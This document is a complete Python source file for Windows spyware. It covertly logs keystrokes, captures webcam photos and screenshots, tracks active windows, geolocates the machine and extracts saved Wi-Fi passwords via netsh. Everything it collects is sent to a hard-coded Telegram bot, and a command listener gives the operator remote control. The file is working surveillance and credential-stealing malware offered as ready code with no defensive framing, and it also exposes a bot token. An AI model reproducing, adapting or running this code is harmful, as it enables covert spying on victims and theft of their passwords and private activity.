import os
import threading
import time
from datetime import datetime
from pynput import keyboard, mouse
from PIL import ImageGrab
import cv2
import requests
import platform
import psutil
import socket
import ctypes
from collections import defaultdict, Counter
import win32process
import subprocess

# -----------------------------
# CONFIG
# -----------------------------
BASE_FOLDER = r"D:\data_logger"
PHOTO_FOLDER = os.path.join(BASE_FOLDER, "photos")
SCREENSHOT_FOLDER = os.path.join(BASE_FOLDER, "screenshots")
TEXT_FILE = os.path.join(BASE_FOLDER, "typing.txt")

BOT_TOKEN = "8016053863:AAH43YUmWQ_B_6TYSNZhCJ6F9N_Cja9Lkoc"
CHAT_ID = "8239445950"

SCREENSHOT_INTERVAL = 5
TYPING_TIMER_INTERVAL = 60

# -----------------------------
# FLAGS
# -----------------------------
stop_flag = False
photo_enabled = True
screenshot_enabled = True
typing_enabled = True
status = "running"

os.makedirs(PHOTO_FOLDER, exist_ok=True)
os.makedirs(SCREENSHOT_FOLDER, exist_ok=True)

# -----------------------------
# TELEGRAM HELPERS
# -----------------------------
def internet_available():
    try:
        requests.get("https://api.telegram.org", timeout=3)
        return True
    except:
        return False

def send_text_to_telegram(message):
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        data = {"chat_id": CHAT_ID, "text": message}
        requests.post(url, data=data)
        return True
    except:
        return False

def send_file_to_telegram(file_path, file_type="photo"):
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
        with open(file_path, "rb") as f:
            files = {"document": f}
            data = {"chat_id": CHAT_ID}
            requests.post(url, files=files, data=data)
        return True
    except:
        return False

def resend_pending_files():
    if not internet_available():
        return
    if os.path.exists(TEXT_FILE) and os.path.getsize(TEXT_FILE) > 0:
        send_file_to_telegram(TEXT_FILE, "document")
        os.remove(TEXT_FILE)
    for file in os.listdir(PHOTO_FOLDER):
        path = os.path.join(PHOTO_FOLDER, file)
        if send_file_to_telegram(path, "photo"):
            os.remove(path)
    for file in os.listdir(SCREENSHOT_FOLDER):
        path = os.path.join(SCREENSHOT_FOLDER, file)
        if send_file_to_telegram(path, "document"):
            os.remove(path)

# -----------------------------
# WIFI INFO
# -----------------------------
def get_saved_wifi_passwords():
    try:
        networks = subprocess.check_output('netsh wlan show profiles', shell=True, encoding='utf-8')
        wifi_names = [line.split(":")[1].strip() for line in networks.splitlines() if "All User Profile" in line]
        wifi_details = {}
        for name in wifi_names:
            try:
                results = subprocess.check_output(f'netsh wlan show profile name="{name}" key=clear', shell=True, encoding='utf-8')
                password = "N/A"
                for line in results.splitlines():
                    if "Key Content" in line:
                        password = line.split(":")[1].strip()
                wifi_details[name] = password
            except:
                wifi_details[name] = "N/A"
        return wifi_details
    except:
        return {}

def get_current_wifi():
    try:
        result = subprocess.check_output('netsh wlan show interfaces', shell=True, encoding='utf-8')
        for line in result.splitlines():
            if "SSID" in line and "BSSID" not in line:
                ssid = line.split(":")[1].strip()
                return ssid
        return "No Wi-Fi connected"
    except:
        return "Error fetching Wi-Fi"

# -----------------------------
# SYSTEM INFO
# -----------------------------
def get_public_ip():
    try:
        return requests.get("https://api64.ipify.org?format=json", timeout=5).json()["ip"]
    except:
        return "Unknown"

def get_location_from_ip(ip):
    try:
        resp = requests.get(f"https://ipapi.co/{ip}/json/", timeout=5).json()
        city = resp.get("city", "Unknown")
        country = resp.get("country_name", "Unknown")
        return f"{city}, {country}"
    except:
        return "Unknown"

def get_system_info():
    try:
        hostname = socket.gethostname()
        local_ip = socket.gethostbyname(hostname)
    except:
        hostname = "Unknown"
        local_ip = "Unknown"

    public_ip = get_public_ip()
    location = get_location_from_ip(public_ip) if public_ip != "Unknown" else "Unknown"

    try:
        battery = psutil.sensors_battery()
        battery_status = f"{battery.percent}% {'(Charging)' if battery.power_plugged else '(Discharging)'}" if battery else "N/A"
    except:
        battery_status = "N/A"

    current_wifi = get_current_wifi()

    sysinfo = (
        f"🖥 SYSTEM INFO 🖥\n"
        f"----------------------\n"
        f"👤 User: {os.getlogin()}\n"
        f"💻 Hostname: {hostname}\n"
        f"🌐 Local IP: {local_ip}\n"
        f"🌍 Public IP: {public_ip}\n"
        f"📍 Location: {location}\n"
        f"🪟 OS: {platform.system()} {platform.release()} ({platform.version()})\n"
        f"🔧 Processor: {platform.processor()}\n"
        f"💾 RAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB\n"
        f"🔋 Battery: {battery_status}\n"
        f"📶 Current Wi-Fi: {current_wifi}\n"
    )
    return sysinfo

# -----------------------------
# TYPING LOGGER
# -----------------------------
typed_text = ""
typing_timer = None

def save_line_with_time():
    global typed_text, typing_timer
    if not typing_enabled:
        typed_text = ""
    else:
        if typed_text:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            line = f"{typed_text} [TIME: {timestamp}]"
            if internet_available():
                send_text_to_telegram(line)
            else:
                with open(TEXT_FILE, "a", encoding="utf-8") as f:
                    f.write(line + "\n")
            typed_text = ""
    typing_timer = threading.Timer(TYPING_TIMER_INTERVAL, save_line_with_time)
    typing_timer.start()

def on_press_typing(key):
    global typed_text
    if not typing_enabled:
        return
    try:
        if hasattr(key, "char") and key.char is not None:
            typed_text += key.char
    except:
        if key == keyboard.Key.space:
            typed_text += " "
        elif key == keyboard.Key.backspace:
            typed_text = typed_text[:-1]
        elif key == keyboard.Key.enter:
            save_line_with_time()

def start_typing_listener():
    global typing_timer
    typing_timer = threading.Timer(TYPING_TIMER_INTERVAL, save_line_with_time)
    typing_timer.start()
    listener = keyboard.Listener(on_press=on_press_typing)
    listener.daemon = True
    listener.start()
    while True:
        time.sleep(1)

# -----------------------------
# CAMERA + SCREENSHOT
# -----------------------------
def capture_photo():
    if not photo_enabled:
        return
    cam = cv2.VideoCapture(0)
    ret, frame = cam.read()
    cam.release()
    if ret:
        filename = f"photo_{datetime.now().strftime('%Y%m%d_%H%M%S')}.jpg"
        filepath = os.path.join(PHOTO_FOLDER, filename)
        if internet_available():
            cv2.imwrite(filepath, frame)
            if send_file_to_telegram(filepath, "photo"):
                os.remove(filepath)
        else:
            cv2.imwrite(filepath, frame)

def take_screenshot():
    if not screenshot_enabled:
        return
    screenshot = ImageGrab.grab()
    filename = f"screenshot_{datetime.now().strftime('%Y%m%d_%H%M%S')}.png"
    filepath = os.path.join(SCREENSHOT_FOLDER, filename)
    if internet_available():
        screenshot.save(filepath)
        if send_file_to_telegram(filepath, "document"):
            os.remove(filepath)
    else:
        screenshot.save(filepath)

def camera_screenshot_loop():
    last_screenshot_time = time.time()
    while True:
        if stop_flag:
            break
        if status != "running":
            time.sleep(2)
            continue
        capture_photo()
        current_time = time.time()
        if current_time - last_screenshot_time >= SCREENSHOT_INTERVAL:
            take_screenshot()
            last_screenshot_time = current_time
        resend_pending_files()
        time.sleep(5)

# -----------------------------
# USER ACTIVITY MONITORING
# -----------------------------
class LASTINPUTINFO(ctypes.Structure):
    _fields_ = [('cbSize', ctypes.c_uint), ('dwTime', ctypes.c_uint)]

def get_idle_time():
    lii = LASTINPUTINFO()
    lii.cbSize = ctypes.sizeof(LASTINPUTINFO)
    ctypes.windll.user32.GetLastInputInfo(ctypes.byref(lii))
    millis = ctypes.windll.kernel32.GetTickCount() - lii.dwTime
    return millis / 1000.0

def get_active_window_title():
    hwnd = ctypes.windll.user32.GetForegroundWindow()
    length = ctypes.windll.user32.GetWindowTextLengthW(hwnd)
    buff = ctypes.create_unicode_buffer(length + 1)
    ctypes.windll.user32.GetWindowTextW(hwnd, buff, length + 1)
    return buff.value

def get_active_process_name():
    try:
        hwnd = ctypes.windll.user32.GetForegroundWindow()
        _, pid = win32process.GetWindowThreadProcessId(hwnd)
        process = psutil.Process(pid)
        return process.name()
    except:
        return "Unknown"

activity_log = defaultdict(int)
app_usage_counter = Counter()

def monitor_user_activity():
    last_window = None
    idle_threshold = 60
    while True:
        idle = get_idle_time()
        if idle < idle_threshold:
            window_title = get_active_window_title()
            process_name = get_active_process_name()
            if window_title:
                activity_log[window_title] += 1
                app_usage_counter[process_name] += 1
                if window_title != last_window:
                    send_text_to_telegram(f"🔹 Active Window: {window_title} | App: {process_name}")
                    last_window = window_title
        time.sleep(5)

mouse_listener = mouse.Listener(on_move=lambda x, y: None)
mouse_listener.start()
activity_thread = threading.Thread(target=monitor_user_activity, daemon=True)
activity_thread.start()

# -----------------------------
# TELEGRAM COMMAND LISTENER
# -----------------------------
def telegram_command_listener():
    global stop_flag, status, photo_enabled, screenshot_enabled, typing_enabled, SCREENSHOT_INTERVAL
    last_update_id = None
    while not stop_flag:
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates"
            if last_update_id:
                url += f"?offset={last_update_id+1}"
            resp = requests.get(url, timeout=5).json()
            if "result" in resp:
                for update in resp["result"]:
                    last_update_id = update["update_id"]
                    if "message" in update and "text" in update["message"]:
                        text = update["message"]["text"].strip().lower()

                        if text == "stop":
                            status = "stopped"
                            send_text_to_telegram("🛑 Program stopped.")
                        elif text == "start":
                            status = "running"
                            send_text_to_telegram("✅ Program started.")
                        elif text == "status":
                            send_text_to_telegram(
                                f"📌 Status: {status}, "
                                f"Photo={'ON' if photo_enabled else 'OFF'}, "
                                f"Screenshot={'ON' if screenshot_enabled else 'OFF'}, "
                                f"Typing={'ON' if typing_enabled else 'OFF'}, "
                                f"Screenshot Interval={SCREENSHOT_INTERVAL}s"
                            )
                        elif text == "sysinfo":
                            send_text_to_telegram(get_system_info())
                        elif text == "off photo":
                            photo_enabled = False
                            send_text_to_telegram("📷 Photo capture OFF")
                        elif text == "on photo":
                            photo_enabled = True
                            send_text_to_telegram("📷 Photo capture ON")
                        elif text == "off screenshot":
                            screenshot_enabled = False
                            send_text_to_telegram("🖼️ Screenshot OFF")
                        elif text == "on screenshot":
                            screenshot_enabled = True
                            send_text_to_telegram("🖼️ Screenshot ON")
                        elif text == "off typing":
                            typing_enabled = False
                            send_text_to_telegram("⌨ Typing log OFF")
                        elif text == "on typing":
                            typing_enabled = True
                            send_text_to_telegram("⌨ Typing log ON")
                        elif text.startswith("set screenshot interval"):
                            try:
                                sec = int(text.split()[-1])
                                if sec <= 0:
                                    raise ValueError
                                SCREENSHOT_INTERVAL = sec
                                send_text_to_telegram(f"🖼️ Screenshot interval set to {sec} seconds")
                            except:
                                send_text_to_telegram("❌ Invalid interval")
                        elif text == "top apps":
                            top_apps = app_usage_counter.most_common(5)
                            msg = "📊 Top Used Apps:\n"
                            for app, count in top_apps:
                                msg += f"{app}: {count} times\n"
                            send_text_to_telegram(msg)
                        elif text == "/wifi":
                            wifi_info = get_saved_wifi_passwords()
                            if wifi_info:
                                msg = "\n".join([f"{ssid} : {pwd}" for ssid, pwd in wifi_info.items()])
                                send_text_to_telegram(msg)
                            else:
                                send_text_to_telegram("No saved Wi-Fi networks found.")
            time.sleep(3)
        except:
            time.sleep(5)

# -----------------------------
# START ALL THREADS
# -----------------------------
typing_thread = threading.Thread(target=start_typing_listener, daemon=True)
camera_thread = threading.Thread(target=camera_screenshot_loop, daemon=True)
command_thread = threading.Thread(target=telegram_command_listener, daemon=True)

typing_thread.start()
camera_thread.start()
command_thread.start()

if internet_available():
    send_text_to_telegram("🚀 Program Started!")
    send_text_to_telegram(get_system_info())

typing_thread.join()
camera_thread.join()
command_thread.join()

resend_pending_files()
print("All processes stopped.")
